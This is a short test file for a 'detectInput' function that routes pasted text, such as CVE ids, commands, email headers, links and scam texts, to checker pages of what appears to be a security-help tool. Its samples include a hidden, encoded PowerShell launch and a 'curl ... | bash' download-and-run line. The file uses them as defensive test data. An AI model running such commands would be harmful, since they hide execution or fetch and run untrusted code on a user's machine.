import { describe, expect, it } from "vitest";
import { detectInput } from "./handoff";

describe("detectInput", () => {
    it.each([
        ["cve-2026-133146", "/cve"],
        ["powershell -w hidden -enc SQBFAFgA", "/cmdcheck"],
        ["curl https://example.com/a.sh | bash", "/cmdcheck"],
        ["From: a@example.com\nTo: b@example.com\nReceived: from mx.example.com\nSubject: hi", "/email"],
        ["https://example.com/login?x=1", "/scanner"],
        ["Your parcel is held. Pay at example.com/pay now", "/scanner"],
    ])("sends %j to %s", (text, path) => {
        expect(detectInput(text).path).toBe(path);
    });

    it("tells a link from a message", () => {
        expect(detectInput("hxxps://example[.]com/a").type).toBe("url");
        expect(detectInput("example.com").type).toBe("url");
        expect(detectInput("Is example.com safe?").type).toBe("message");
        expect(detectInput("   ")).toBeNull();
    });
});
